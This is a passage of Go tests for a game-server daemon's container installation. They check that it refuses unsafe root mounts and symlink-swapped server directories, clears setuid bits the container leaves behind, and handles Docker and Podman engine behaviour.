		{user: "0:1000", wantRefusal: "into an installation container that runs as root"},
		{user: "steam", wantRefusal: `into an installation container that runs as "steam", a user the image may give uid 0`},
		{user: "1000:1000"},
	}

	for layoutName, unsafe := range layouts {
		for _, u := range users {
			for engineName, newEngine := range containerEngines {
				t.Run(layoutName+"/"+u.user+"/"+engineName, func(t *testing.T) {
					t.Parallel()

					stand := givenContainerInstallStand(t, "", map[string]string{keyDockerInstallationUser: u.user})
					unsafe(t, stand)

					result, err, out := stand.install(t, context.Background(), newEngine)

					if u.wantRefusal == "" {
						require.NoError(t, err, out)
						assert.True(t, stand.engine.asked("start"))

						return
					}

					require.Error(t, err, out)
					assert.Equal(t, domain.ErrorResult, result)
					assert.Contains(t, err.Error(), "refusing to mount "+stand.serverDir+" "+u.wantRefusal)
					assert.Contains(t, err.Error(), "is writable by group or others")
					assert.False(t, stand.engine.asked("create"), "the engine is not asked for a container")
				})
			}
		}
	}
}

// A refusal tells where root was asked for, that a script which needs root
// installs once the layout is safe, and every directory to give to root for
// that, so that one change is enough.
func TestContainerInstall_RootRefusalTellsWhatToChange(t *testing.T) {
	t.Parallel()

	for engineName, newEngine := range containerEngines {
		t.Run(engineName, func(t *testing.T) {
			t.Parallel()

			stand := givenContainerInstallStand(t, "", map[string]string{keyDockerInstallationUser: ""})
			stand.gameMod[keyDockerInstallationUser] = "root"

			servers := filepath.Join(stand.cfg.WorkPath, "servers")
			require.NoError(t, os.Chmod(stand.cfg.WorkPath, 0o775))
			require.NoError(t, os.Chmod(servers, 0o777))

			workPath, err := filepath.EvalSymlinks(stand.cfg.WorkPath)
			require.NoError(t, err)
			servers = filepath.Join(workPath, "servers")

			result, err, out := stand.install(t, context.Background(), newEngine)

			require.Error(t, err, out)
			assert.Equal(t, domain.ErrorResult, result)
			assert.Contains(t, err.Error(), "refusing to mount "+stand.serverDir+" into an installation container "+
				`that runs as root, as docker_installation_user "root" in the game mod metadata asks`)
			assert.Contains(t, err.Error(), "a script that needs root, to install packages or change owners, "+
				"installs only once the work directory and every directory above the server directory belong to "+
				"root and are writable by no one else ("+rootLayoutCommand([]string{workPath, servers})+"; "+
				workDirHomeNote+")")
			assert.Contains(t, err.Error(), "installs as the user the game server runs as once "+
				"docker_installation_user is removed from the game mod metadata, as an empty server variable "+
				"does not override it")
			assert.Contains(t, err.Error(), strconv.Quote(workPath)+" is writable by group or others (-rwxrwxr-x), "+
				strconv.Quote(servers)+" is writable by group or others (-rwxrwxrwx): a user other than root can change")
			assert.False(t, stand.engine.asked("create"), "the engine is not asked for a container")
		})
	}
}

// Where root of a container is root of the node, a daemon that does not run
// as root can neither clear the set-user-ID bits of what root leaves in the
// server directory nor remove it: it does not run a container that may run as
// root there. An engine that runs rootless, or maps the users of containers,
// runs it. The refusal tells every way the installation runs: by a daemon
// that runs as root, or, for a user given by name, as a numeric uid:gid, and
// for root asked for, without root where the script needs none.
func TestContainerInstall_RootRefusedOnARootfulEngineByADaemonThatIsNotRoot(t *testing.T) {
	t.Parallel()

	if os.Geteuid() == 0 || !containerRootIsNodeRoot {
		t.Skip("only a daemon that is not root, on the kernel the containers run on, refuses")
	}

	users := []struct {
		user        string
		wantRefusal string
	}{
		{
			user: "root",
			wantRefusal: `as root, as docker_installation_user "root" in the server variables asks: a script that ` +
				"needs root, to install packages or change owners, runs once the daemon runs as root; one that " +
				"needs no root installs as the user the game server runs as once docker_installation_user is " +
				"removed from the server variables: ",
		},
		{
			user: "steam",
			wantRefusal: `as "steam", a user the image may give uid 0, as docker_installation_user in the server ` +
				"variables asks: it runs once the daemon runs as root, or once docker_installation_user in the " +
				"server variables is a numeric uid:gid: ",
		},
		{user: "1000:1000"},
	}

	for _, u := range users {
		for _, rootful := range []bool{true, false} {
			for engineName, newEngine := range containerEngines {
				t.Run(fmt.Sprintf("%s/rootful_%t/%s", u.user, rootful, engineName), func(t *testing.T) {
					t.Parallel()

					stand := givenContainerInstallStand(t, "", map[string]string{keyDockerInstallationUser: u.user})
					stand.engine.rootful = rootful

					result, err, out := stand.install(t, context.Background(), newEngine)

					if u.wantRefusal == "" || !rootful {
						require.NoError(t, err, out)
						assert.True(t, stand.engine.asked("start"))
						assert.NotContains(t, out, "Locked the server directory",
							"a daemon that is not root can give the server directory to no one")
						assertMode(t, stand.serverDir, os.ModeDir|0o755)

						return
					}

					require.Error(t, err, out)
					assert.Equal(t, domain.ErrorResult, result)
					assert.Contains(t, err.Error(), "refusing to run the installation container "+u.wantRefusal+
						"the daemon does not run as root and the container engine runs containers as root of the node, "+
						"so the daemon could not clear what root leaves in the server directory")
					assert.NotContains(t, err.Error(), "rootless", "the refusal recommends nothing that does not work")
					assert.False(t, stand.engine.asked("create"), "the engine is not asked for a container")
				})
			}
		}
	}
}

// Docker tells among its security options what it runs the users of its
// containers as: as the users of the node, root included; as the user a
// rootless engine runs as; or, where it remaps them, as other uids of the
// node.
func TestDocker_ContainerUsers(t *testing.T) {
	t.Parallel()

	tests := map[string]struct {
		options []string
		want    engineUsers
	}{
		"rootful": {
			options: []string{"name=apparmor", "name=seccomp,profile=builtin", "name=cgroupns"},
			want:    nodeUsers,
		},
		"rootless": {
			options: []string{"name=seccomp,profile=builtin", "name=rootless", "name=cgroupns"},
			want:    rootlessEngine,
		},
		"userns_remap": {
			options: []string{"name=apparmor", "name=seccomp,profile=builtin", "name=userns"},
			want:    remappedUsers,
		},
		"rootless_told_before_userns_remap": {
			options: []string{"name=rootless", "name=userns"},
			want:    remappedUsers,
		},
	}

	for name, tt := range tests {
		t.Run(name, func(t *testing.T) {
			t.Parallel()

			engine := http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
				if !strings.HasSuffix(r.URL.Path, "/info") {
					notFound(w)

					return
				}

				w.Header().Set("Content-Type", "application/json")
				_ = json.NewEncoder(w).Encode(map[string]any{"SecurityOptions": tt.options})
			})

			pm, ok := containerEngines["docker"](t, &config.Config{}, engine).(*Docker)
			require.True(t, ok)

			got, err := pm.containerUsers(context.Background())

			require.NoError(t, err)
			assert.Equal(t, tt.want, got)
		})
	}
}

// Podman creates a volume the image declares empty with the container, and
// fills it from the image only when it starts the container: until then its
// archive endpoint has nothing in it. Where it has no /etc/passwd in the
// installation container, the daemon asks it what the image declares, and
// tells a volume the file lies below as such, not as a file the image does not
// have. Podman goes by the paths of the volumes as written.
func TestPodman_InstallArchive(t *testing.T) {
	t.Parallel()

	tests := map[string]struct {
		engine  func(e *fakeEngine)
		wantErr error
		want    string
	}{
		"passwd_in_the_image": {
			engine: func(*fakeEngine) {},
		},
		"a_volume_elsewhere": {
			engine: func(e *fakeEngine) { e.imageVolumes = []string{"/data", "/etc2", "/etc.d", "/etc/ssl"} },
		},
		"no_passwd": {
			engine:  func(e *fakeEngine) { e.noImagePasswd = true },
			wantErr: os.ErrNotExist,
			want:    "/etc/passwd in the container",
		},
		"no_passwd_and_a_volume_elsewhere": {
			engine: func(e *fakeEngine) {
				e.noImagePasswd = true
				e.imageVolumes = []string{"/data", "/etc2"}
			},
			wantErr: os.ErrNotExist,
			want:    "/etc/passwd in the container",
		},
		"etc_a_volume": {
			engine:  func(e *fakeEngine) { e.imageVolumes = []string{"/data", "/etc"} },
			wantErr: errImageVolumeUnfilled,
			want: "the image declares /etc a volume: podman fills a volume the image declares only when it " +
				"starts the container, and has nothing in it to send before",
		},
		"etc_a_volume_with_a_slash": {
			engine:  func(e *fakeEngine) { e.imageVolumes = []string{"/etc/"} },
			wantErr: errImageVolumeUnfilled,
			want:    "the image declares /etc a volume: ",
		},
		"etc_a_volume_and_one_in_it": {
			engine:  func(e *fakeEngine) { e.imageVolumes = []string{"/etc/ssl", "/etc"} },
			wantErr: errImageVolumeUnfilled,
			want:    "the image declares /etc a volume: ",
		},
		"the_engine_fails_to_tell_the_image": {
			engine: func(e *fakeEngine) {
				e.imageVolumes = []string{"/etc"}
				e.failOn = "inspect image"
			},
			wantErr: errPodmanInspectImage,
			want: "podman has no /etc/passwd in the installation container, and did not tell whether the image " +
				`declares a volume over it: {"message":"image not known"}: failed to inspect image`,
		},
	}

	for name, tt := range tests {
		t.Run(name, func(t *testing.T) {
			t.Parallel()

			engine := &fakeEngine{serverDir: t.TempDir(), imagePasswd: "steam:x:1000:1000::/:/bin/sh\n"}
			tt.engine(engine)

			pm, ok := containerEngines["podman"](t, &config.Config{}, engine).(*Podman)
			require.True(t, ok)

			stream, err := pm.installArchive(fakeContainerID)(context.Background(), imagePasswdPath)

			if tt.wantErr == nil {
				require.NoError(t, err)
				defer stream.Close()

				passwd, err := archivedFile(stream)
				require.NoError(t, err)

				content, err := io.ReadAll(passwd)
				require.NoError(t, err)
				assert.Equal(t, engine.imagePasswd, string(content))
				assert.False(t, engine.asked("inspect image"), "nothing more is asked for a file that is there")

				return
			}

			require.ErrorIs(t, err, tt.wantErr)
			assert.Nil(t, stream)
			assert.Contains(t, err.Error(), tt.want)

			if !errors.Is(tt.wantErr, os.ErrNotExist) {
				assert.NotErrorIs(t, err, os.ErrNotExist, "the image is not told to have no /etc/passwd")
			}

			assert.Equal(t, []string{"read /etc/passwd", "inspect", "inspect image"}, engine.seen().events)
		})
	}
}

// The path of the server directory leads to the directory the installation
// opened when the container is created and when it is started, or the
// container does not run: a symlink put in its place would have the engine
// mount whatever the link names.
func TestContainerInstall_MountSourceReplaced(t *testing.T) {
	t.Parallel()

	replacements := map[string]func(t *testing.T, s *containerInstallStand){
		"by_a_symlink_to_a_directory_outside": func(t *testing.T, s *containerInstallStand) {
			t.Helper()

			require.NoError(t, os.Rename(s.serverDir, s.serverDir+".moved"))
			require.NoError(t, os.Symlink(s.outside, s.serverDir))
		},
		"by_another_directory": func(t *testing.T, s *containerInstallStand) {
			t.Helper()

			require.NoError(t, os.Rename(s.serverDir, s.serverDir+".moved"))
			require.NoError(t, os.Mkdir(s.serverDir, 0o755))
		},
		"by_a_symlink_to_nothing": func(t *testing.T, s *containerInstallStand) {
			t.Helper()

			require.NoError(t, os.Rename(s.serverDir, s.serverDir+".moved"))
			require.NoError(t, os.Symlink(filepath.Join(s.outside, "absent"), s.serverDir))
		},
		"by_a_symlink_through_a_file": func(t *testing.T, s *containerInstallStand) {
			t.Helper()

			require.NoError(t, os.Rename(s.serverDir, s.serverDir+".moved"))
			require.NoError(t, os.Symlink(filepath.Join(s.secret, "x"), s.serverDir))
		},
	}

	moments := map[string]func(e *fakeEngine, replace func()){
		"before_the_container_is_created": func(e *fakeEngine, replace func()) { e.beforeCreate = replace },
		"before_the_container_starts":     func(e *fakeEngine, replace func()) { e.onArchive = replace },
	}

	for replacementName, replace := range replacements {
		for momentName, at := range moments {
			for engineName, newEngine := range containerEngines {
				t.Run(replacementName+"/"+momentName+"/"+engineName, func(t *testing.T) {
					t.Parallel()

					stand := givenContainerInstallStand(t, "", map[string]string{keyDockerInstallationUser: "1000:1000"})
					at(stand.engine, func() { replace(t, stand) })

					result, err, out := stand.install(t, context.Background(), newEngine)

					require.Error(t, err, out)
					assert.Equal(t, domain.ErrorResult, result)
					assert.Contains(t, err.Error(), "refusing to mount "+stand.serverDir)
					assert.Contains(t, err.Error(), "leads to another directory than the server directory")
					// Whether what the link names is there is not told.
					assert.NotContains(t, err.Error(), "no such file")
					assert.NotContains(t, err.Error(), "not a directory")
					assert.False(t, stand.engine.asked("start"), "the container is not started")
					stand.assertOutsideUntouched(t)

					if stand.engine.asked("create") {
						assert.True(t, stand.engine.asked("remove"), "the container that was created is removed")
					}
				})
			}
		}
	}
}

// What the container leaves in the server directory runs on the node once it
// is gone. The server directory is checked however the installation ends.
func TestContainerInstall_SweepsWhateverTheInstallationEndsWith(t *testing.T) {
	t.Parallel()

	endings := map[string]struct {
		exitCode  int
		cancel    bool
		wantError string
	}{
		"success":   {wantError: ""},
		"failure":   {exitCode: 1, wantError: "exit code 1"},
		"cancelled": {cancel: true, wantError: "error waiting for installation container"},
	}

	for endingName, ending := range endings {
		for engineName, newEngine := range containerEngines {
			t.Run(endingName+"/"+engineName, func(t *testing.T) {
				t.Parallel()

				stand := givenContainerInstallStand(t, "", map[string]string{keyDockerInstallationUser: "1000:1000"})
				stand.engine.exitCode = ending.exitCode
				stand.engine.onStart = func() {
					require.NoError(t, os.MkdirAll(stand.path("bin"), 0o755))
					require.NoError(t, os.WriteFile(stand.path("bin/srcds"), []byte("ELF"), 0o755))
					require.NoError(t, os.Chmod(stand.path("bin/srcds"), 0o755|os.ModeSetuid))
				}

				ctx, cancel := context.WithCancel(context.Background())
				defer cancel()

				if ending.cancel {
					stand.engine.waiting = make(chan struct{})

					go func() {
						<-stand.engine.waiting
						cancel()
					}()
				}

				result, err, out := stand.install(t, ctx, newEngine)

				if ending.wantError == "" {
					require.NoError(t, err, out)
					assert.Equal(t, domain.SuccessResult, result)
				} else {
					require.Error(t, err, out)
					assert.Contains(t, err.Error(), ending.wantError)
					assert.Equal(t, domain.ErrorResult, result)
				}

				assert.True(t, stand.engine.asked("remove"), "the container is removed")
				assertMode(t, stand.path("bin/srcds"), 0o755)
				assert.Contains(t, out,
					"Cleared set-user-ID and set-group-ID bits and file capabilities of 1 entries: bin/srcds")
			})
		}
	}
}

// fileManagerServers tells a confiner the game servers the way the file
// manager is told them, see fsutil.WithServerTenants.
type fileManagerServers []fsutil.ServerDir

func (s fileManagerServers) ServerDirs() []string {
	dirs := make([]string, 0, len(s))
	for _, server := range s {
		dirs = append(dirs, server.Dir)
	}

	return dirs
}

func (s fileManagerServers) ServerTenants() []fsutil.ServerDir {
	return s
}

// From before the installation container is created until the sweep is over,
// the file manager of the panel, uploads and archives change nothing in the
// server directory: they work as root, and a set-user-ID file they moved from a
// directory the sweep had not reached yet into one it had passed would stay as
// the container left it. Nor does the file manager read there, as its requests
// are made for the game server user, whose directory the installation may lock
// to root meanwhile; a confiner that does not make them so reads on. Once the
// installation is over, the file manager reads and changes the directory again.
func TestContainerInstall_FileChangesWaitForTheSweep(t *testing.T) {
	t.Parallel()

	for engineName, newEngine := range containerEngines {
		t.Run(engineName, func(t *testing.T) {
			t.Parallel()

			stand := givenContainerInstallStand(t, "", map[string]string{keyDockerInstallationUser: "1000:1000"})
			// The panel names the server directory as the root of what it does
			// on behalf of the server, and none for what it does on the node.
			confiner := fsutil.NewConfiner(stand.cfg.WorkPath, fsutil.WithRoot("/servers/test"))
			node := fsutil.NewConfiner(stand.cfg.WorkPath)
			fileManager := fsutil.NewConfiner(stand.cfg.WorkPath,
				fsutil.WithServerTenants(fileManagerServers{{Dir: "/servers/test"}}), fsutil.WithRoot("/servers/test"))

			refused := map[string]bool{}

			tryChange := func(when string) {
				refused[when] = true

				for p, c := range map[string]*fsutil.Confiner{
					"servers/test/unvisited/su": confiner,
					"servers/test":              confiner,
					"servers":                   node,
				} {
					placed, err := c.ResolveChange(p, fsutil.TargetEntry)
					if err == nil {
						_ = placed.Close()
					}

					if !errors.Is(err, fsutil.ErrServerDirHeld) {
						refused[when] = false

						t.Logf("a change to %s %s: %v", p, when, err)
					}
				}

				read, err := confiner.Resolve("servers/test/unvisited/su", fsutil.TargetEntry)
				if assert.NoError(t, err, "reading goes on %s where the request is not made for the tenant", when) {
					_ = read.Close()
				}

				read, err = fileManager.Resolve("servers/test/unvisited/su", fsutil.TargetEntry)
				if err == nil {
					_ = read.Close()
				}

				if !errors.Is(err, fsutil.ErrServerDirHeld) {
					refused[when] = false

					t.Logf("a read of the file manager %s: %v", when, err)
				}
			}

			stand.engine.beforeCreate = func() { tryChange("before the container is created") }
			stand.engine.onStart = func() {
				assert.NoError(t, os.MkdirAll(stand.path("unvisited"), 0o755))
				assert.NoError(t, os.WriteFile(stand.path("unvisited/su"), []byte("ELF"), 0o755))
				assert.NoError(t, os.Chmod(stand.path("unvisited/su"), 0o755|os.ModeSetuid))

				tryChange("while the container runs")
			}
			stand.engine.onRemove = func() { tryChange("when the container is removed, before the sweep") }

			// The sweep reports what it changed once it is over.
			out := &watchedOutput{
				match:   "Cleared set-user-ID and set-group-ID bits",
				onMatch: func() { tryChange("when the sweep is over") },
			}

			_, err := newEngine(t, stand.cfg, stand.engine).Install(context.Background(), stand.server, out)
			require.NoError(t, err, out.String())

			assert.Equal(t, map[string]bool{
				"before the container is created":                 true,
				"while the container runs":                        true,
				"when the container is removed, before the sweep": true,
				"when the sweep is over":                          true,
			}, refused)
			assertMode(t, stand.path("unvisited/su"), 0o755)

			placed, err := confiner.ResolveChange("servers/test/unvisited/su", fsutil.TargetEntry)
			require.NoError(t, err, "the server directory takes changes again once the sweep is over")
			require.NoError(t, placed.Close())

			for _, resolve := range []func(string, fsutil.Target) (*fsutil.Confined, error){
				fileManager.Resolve, fileManager.ResolveChange,
			} {
				placed, err = resolve("servers/test/unvisited/su", fsutil.TargetEntry)
				require.NoError(t, err, "the file manager reads and changes the server directory again")
				require.NoError(t, placed.Close())
			}
		})
	}
}

// watchedOutput is the output of an installation that runs onMatch on the
// first write that holds match.
type watchedOutput struct {
	mu      sync.Mutex
	buf     bytes.Buffer
	match   string
	onMatch func()
}

func (o *watchedOutput) Write(p []byte) (int, error) {
	o.mu.Lock()

	var onMatch func()
	if o.onMatch != nil && bytes.Contains(p, []byte(o.match)) {
		onMatch, o.onMatch = o.onMatch, nil
	}

	n, err := o.buf.Write(p)
	o.mu.Unlock()

	if onMatch != nil {
		onMatch()
	}

	return n, err
}

func (o *watchedOutput) String() string {
	o.mu.Lock()
	defer o.mu.Unlock()

	return o.buf.String()
}

// A file operation that began in the server directory before the installation
// may still move things around when the sweep runs: the installation waits for
// it before it creates the container.
func TestContainerInstall_WaitsForTheFileOperationsGoingOn(t *testing.T) {
	t.Parallel()

	for engineName, newEngine := range containerEngines {
		t.Run(engineName, func(t *testing.T) {
			t.Parallel()

			stand := givenContainerInstallStand(t, "", map[string]string{keyDockerInstallationUser: "1000:1000"})

			going, err := fsutil.NewConfiner(stand.cfg.WorkPath).ResolveChange(
				"servers/test/upload.bin", fsutil.TargetEntry,
			)
			require.NoError(t, err)

			installer := newEngine(t, stand.cfg, stand.engine)
			waiting := make(chan struct{})
			out := &watchedOutput{
				match:   "Waiting for the file operations going on in the server directory to end",
				onMatch: func() { close(waiting) },
			}
			done := make(chan error, 1)

			go func() {
				_, err := installer.Install(context.Background(), stand.server, out)
				done <- err
			}()

			select {
			case <-waiting:
			case err := <-done:
				t.Fatalf("the installation did not wait for the file operation going on: %v\n%s", err, out)
			case <-time.After(10 * time.Second):
				t.Fatal("the installation neither waits nor ends")
			}

			assert.False(t, stand.engine.asked("create"), "no container is created while the operation goes on")

			require.NoError(t, going.Close())

			select {
			case err := <-done:
				require.NoError(t, err, out.String())
			case <-time.After(10 * time.Second):
				t.Fatal("the installation still waits once the operation is over")
			}

			assert.True(t, stand.engine.asked("create"))
		})
	}
}

// A container that exited with success and then could not be removed runs no
// more, and the next installation removes it: the installation succeeds with
// a warning. One that failed fails the installation with its own error.
func TestContainerInstall_ContainerThatCouldNotBeRemoved(t *testing.T) {
	t.Parallel()

	endings := map[string]struct {
		exitCode    int
		wantError   string
		wantWarning string
	}{
		"success": {wantWarning: "the container has exited and the next installation removes it"},
		"failure": {
			exitCode:    1,
			wantError:   "exit code 1",
			wantWarning: "the server directory is checked while it may still be running",
		},
	}

	for endingName, ending := range endings {
		for engineName, newEngine := range containerEngines {
			t.Run(endingName+"/"+engineName, func(t *testing.T) {
				t.Parallel()

				stand := givenContainerInstallStand(t, "", map[string]string{keyDockerInstallationUser: "1000:1000"})
				stand.engine.exitCode = ending.exitCode
				stand.engine.removeFails = true

				result, err, out := stand.install(t, context.Background(), newEngine)

				if ending.wantError == "" {
					require.NoError(t, err, out)
					assert.Equal(t, domain.SuccessResult, result)
				} else {
					require.Error(t, err, out)
					assert.Contains(t, err.Error(), ending.wantError)
					assert.NotContains(t, err.Error(), "failed to remove the installation container")
					assert.Equal(t, domain.ErrorResult, result)
				}

				assert.Contains(t, out, "Warning: failed to remove the installation container")
				assert.Contains(t, out, ending.wantWarning)
				assert.Contains(t, out, "Checked the files the installation left in the server directory.")
			})
		}
	}
}

// libpodWaitStub stands in front of the fake engine and answers the wait for
// the installation container itself, and the request for its output.
type libpodWaitStub struct {
	engine *fakeEngine
	// delay is how long the container runs.
	delay time.Duration
	// fail has the wait fail.
	fail bool
	// waiting, when set, is closed once the daemon waits for the container.
	waiting chan struct{}
	// logs, when set, answers the request for the output, see
	// fakeEngine.ServeHTTP.
	logs http.HandlerFunc
}

func (s *libpodWaitStub) ServeHTTP(w http.ResponseWriter, r *http.Request) {
	ours := "/containers/" + fakeContainerID

	switch {
	case r.Method == http.MethodPost && strings.HasSuffix(r.URL.Path, ours+"/wait"):
		s.engine.record("wait")

		if s.waiting != nil {
			close(s.waiting)
		}

		if s.fail {
			http.Error(w, "the container vanished", http.StatusInternalServerError)

			return
		}

		select {
		case <-time.After(s.delay):
		case <-r.Context().Done():
			return
		}

		w.WriteHeader(http.StatusOK)
		_, _ = io.WriteString(w, "0\n")
	case r.Method == http.MethodGet && strings.HasSuffix(r.URL.Path, ours+"/logs"):
		s.engine.record("logs")

		if s.logs != nil {
			s.logs(w, r)

			return
		}

		w.WriteHeader(http.StatusOK)
		_, _ = io.WriteString(w, "output of the script\n")
	default:
		s.engine.ServeHTTP(w, r)
	}
}

// Podman is waited for as long as the installation runs, a SteamCMD download
// that outlasts the timeout of the requests that answer at once included, and
// the output of the script is written however the wait ends.
func TestPodmanInstall_WaitsAsLongAsTheContainerRuns(t *testing.T) {
	t.Parallel()

	tests := map[string]struct {
		stub       libpodWaitStub
		endContext bool
		wantError  string
	}{
		"container_outlasts_the_request_timeout": {stub: libpodWaitStub{delay: 1500 * time.Millisecond}},
		"wait_fails": {
			stub:      libpodWaitStub{fail: true},
			wantError: "error waiting for installation container",
		},
		"installation_context_ends": {
			stub:       libpodWaitStub{delay: 10 * time.Second},
			endContext: true,
			wantError:  "error waiting for installation container",
		},
	}

	for name, tt := range tests {
		t.Run(name, func(t *testing.T) {
			t.Parallel()

			stand := givenContainerInstallStand(t, "", map[string]string{keyDockerInstallationUser: "1000:1000"})
			stub := tt.stub
			stub.engine = stand.engine

			ctx, cancel := context.WithCancel(context.Background())
			defer cancel()

			if tt.endContext {
				stub.waiting = make(chan struct{})
				waiting := stub.waiting

				go func() {
					<-waiting
					cancel()
				}()
			}

			pm, ok := containerEngines["podman"](t, stand.cfg, &stub).(*Podman)
			require.True(t, ok)
			pm.httpClient.Timeout = 500 * time.Millisecond

			out := &bytes.Buffer{}
			result, err := pm.Install(ctx, stand.server, out)

			if tt.wantError == "" {
				require.NoError(t, err, out.String())
				assert.Equal(t, domain.SuccessResult, result)
			} else {
				require.Error(t, err, out.String())
				assert.Contains(t, err.Error(), tt.wantError)
				assert.Equal(t, domain.ErrorResult, result)
			}

			assert.Contains(t, out.String(), "output of the script")
			assert.Equal(t,
				[]string{"remove-stale", "create", "archive", "start", "wait", "logs", "remove"},
				stand.engine.seen().events,
			)
		})
	}
}

// Where the work directory belongs to the user the game servers run as, a
// symlink can stand in place of a server directory. The installation is over
// before anything is written and before the engine is asked for a container
// with the tree the link names mounted into it.
func TestContainerInstall_ServerDirReplacedByASymlink(t *testing.T) {
	t.Parallel()

	links := map[string]func(s *containerInstallStand) string{
		"absolute_link": func(s *containerInstallStand) string { return s.outside },
		"relative_link": func(*containerInstallStand) string { return "../../outside" },
	}

	for linkName, link := range links {
		for engineName, newEngine := range containerEngines {
			t.Run(linkName+"/"+engineName, func(t *testing.T) {
				t.Parallel()

				stand := givenContainerInstallStand(t, "", nil)
				require.NoError(t, os.Remove(stand.serverDir))
				require.NoError(t, os.Symlink(link(stand), stand.serverDir))

				result, err, out := stand.install(t, context.Background(), newEngine)

				stand.assertOutsideUntouched(t)
				require.Error(t, err, out)
				assert.Contains(t, err.Error(), "failed to open server directory inside the work directory")
				assert.Contains(t, err.Error(), "path escapes from parent")
				assert.Equal(t, domain.ErrorResult, result)
				assert.False(t, stand.engine.asked("create"), "the engine is not asked for a container")
			})
		}
	}
}

// The tenant of gameapctl's layout owns the work directory. Root in the
// installation container would write wherever a symlink put there leads.
func TestContainerInstallAsRoot_RootRefusedWhereThePathBelongsToTheTenant(t *testing.T) {
	t.Parallel()
	requireRoot(t)

	layouts := map[string]func(t *testing.T, s *containerInstallStand){
		"servers_directory_of_the_tenant": func(t *testing.T, s *containerInstallStand) {
			t.Helper()

			require.NoError(t, os.Chown(filepath.Join(s.cfg.WorkPath, "servers"), tenantUID, tenantGID))
		},
		"work_directory_of_the_tenant": func(t *testing.T, s *containerInstallStand) {
			t.Helper()

			require.NoError(t, os.Chown(s.cfg.WorkPath, tenantUID, tenantGID))
		},
		"sticky_servers_directory_with_a_server_directory_of_the_tenant": func(t *testing.T, s *containerInstallStand) {
			t.Helper()

			require.NoError(t, os.Chmod(filepath.Join(s.cfg.WorkPath, "servers"), 0o777|os.ModeSticky))
			require.NoError(t, os.Chown(s.serverDir, tenantUID, tenantGID))
		},
	}

	for layoutName, layout := range layouts {
		for engineName, newEngine := range containerEngines {
			t.Run(layoutName+"/"+engineName, func(t *testing.T) {
				t.Parallel()

				stand := givenContainerInstallStand(t, "", map[string]string{keyDockerInstallationUser: "root"})
				layout(t, stand)

				_, err, out := stand.install(t, context.Background(), newEngine)

				require.Error(t, err, out)
				assert.Contains(t, err.Error(), "refusing to mount "+stand.serverDir+" into an installation container that runs as root")
				assert.Contains(t, err.Error(), "a user other than root can change which directory the path")
				assert.False(t, stand.engine.asked("create"), "the engine is not asked for a container")
			})
		}
	}
}

// Where nobody but root can change the path, root may install, and whatever it
// leaves is handed to the game server user afterwards.
func TestContainerInstallAsRoot_RootInstallsWhereOnlyRootCanChangeThePath(t *testing.T) {
	t.Parallel()
	requireRoot(t)
	uid, gid := requireGameap(t)

	for engineName, newEngine := range containerEngines {
		t.Run(engineName, func(t *testing.T) {
			t.Parallel()

			stand := givenContainerInstallStand(t, "gameap", map[string]string{keyDockerInstallationUser: "root"})
			stand.engine.onStart = func() {
				require.NoError(t, os.WriteFile(stand.path("srcds_run"), []byte("#!/bin/sh"), 0o755))
			}

			_, err, out := stand.install(t, context.Background(), newEngine)

			require.NoError(t, err, out)
			assert.Contains(t, out, "Warning: the installation container runs as root")

			for _, name := range []string{".", "srcds_run"} {
				assert.Equal(t, uid, ownerOf(t, stand.path(name)), name)
				assert.Equal(t, gid, groupOf(t, stand.path(name)), name)
			}
		})
	}
}

// A game imported from a Pelican egg asks for root in its game mod metadata,
// which an empty server variable does not override. Where the work directory
// belongs to the tenant, as gameapctl lays it out, the installation is refused
// before anything changes, and the refusal names the game mod metadata and
// every directory to give to root, with the command that does it. gameapctl
// makes the work directory the home of the tenant with useradd -m, which
// leaves it 0700 (Debian 13, the Red Hat family) or 0750 (Ubuntu 22.04 and
// later). Once root has run that command, the tenant still reaches its server
// directory, and root installs.
func TestContainerInstallAsRoot_ImportedEggOnTheLayoutOfGameapctl(t *testing.T) {
	t.Parallel()
	requireRoot(t)

	for _, homeMode := range []os.FileMode{0o700, 0o750} {
		for engineName, newEngine := range containerEngines {
			t.Run(fmt.Sprintf("home_%04o/%s", homeMode, engineName), func(t *testing.T) {
				t.Parallel()

				stand := givenContainerInstallStand(t, "", map[string]string{keyDockerInstallationUser: ""})
				stand.gameMod[keyDockerInstallationUser] = "root"
				openPathTo(t, stand.cfg.WorkPath)

				workPath, err := filepath.EvalSymlinks(stand.cfg.WorkPath)
				require.NoError(t, err)
				servers := filepath.Join(workPath, "servers")

				for _, dir := range []string{workPath, servers, stand.serverDir} {
					require.NoError(t, os.Chown(dir, tenantUID, tenantGID))
				}

				require.NoError(t, os.Chmod(workPath, homeMode))

				_, err, out := stand.install(t, context.Background(), newEngine)

				require.Error(t, err, out)
				assert.Contains(t, err.Error(),
					`runs as root, as docker_installation_user "root" in the game mod metadata asks`)
				command := rootLayoutCommand([]string{workPath, servers})
				assert.Contains(t, err.Error(), "("+command+"; "+workDirHomeNote+")")
				assert.Contains(t, err.Error(), "as an empty server variable does not override it")
				assert.False(t, stand.engine.asked("create"), "the engine is not asked for a container")
				assert.Equal(t, tenantUID, ownerOf(t, stand.serverDir), "a refused installation changes no owner")

				output, err := exec.Command("sh", "-c", command).CombinedOutput()
				require.NoError(t, err, string(output))

				_, err = checkRootMountLayout(workPath, stand.serverDir)
				require.NoError(t, err, "the command gives the layout a root installation container is mounted on")

				enter := exec.Command("sh", "-c", `cd "$1"`, "sh", stand.serverDir)
				enter.Dir = "/"
				enter.SysProcAttr = &syscall.SysProcAttr{
					Credential: &syscall.Credential{Uid: tenantUID, Gid: tenantGID},
				}
				output, err = enter.CombinedOutput()
				assert.NoError(t, err, "the tenant reaches its server directory: %s", output)

				_, err, out = stand.install(t, context.Background(), newEngine)

				require.NoError(t, err, out)
				assert.Equal(t, "root", stand.engine.seen().created.user)
			})
		}
	}
}

// The installation container of a server with a user runs as that user, as
// its game server container does, even where the daemon runs as root. The
// daemon makes the server directory of a new server, and of one a reinstall
// removed, as root: it is handed to that user before the container starts, or
// the container could write nothing into it. What holds it stays root's.
func TestContainerInstallAsRoot_DefaultUser(t *testing.T) {
	t.Parallel()
	requireRoot(t)
	uid, gid := requireGameap(t)

	for engineName, newEngine := range containerEngines {
		t.Run(engineName, func(t *testing.T) {
			t.Parallel()

			stand := givenContainerInstallStand(t, "gameap", nil)
			servers := filepath.Dir(stand.serverDir)
			require.NoError(t, os.RemoveAll(servers))
			openPathTo(t, stand.cfg.WorkPath)

			stand.engine.onStart = func() {
				assert.Equal(t, uid, ownerOf(t, stand.serverDir), "the server directory is handed over before")

				write := exec.Command("touch", "server.jar")
				write.Dir = stand.serverDir
				write.SysProcAttr = &syscall.SysProcAttr{
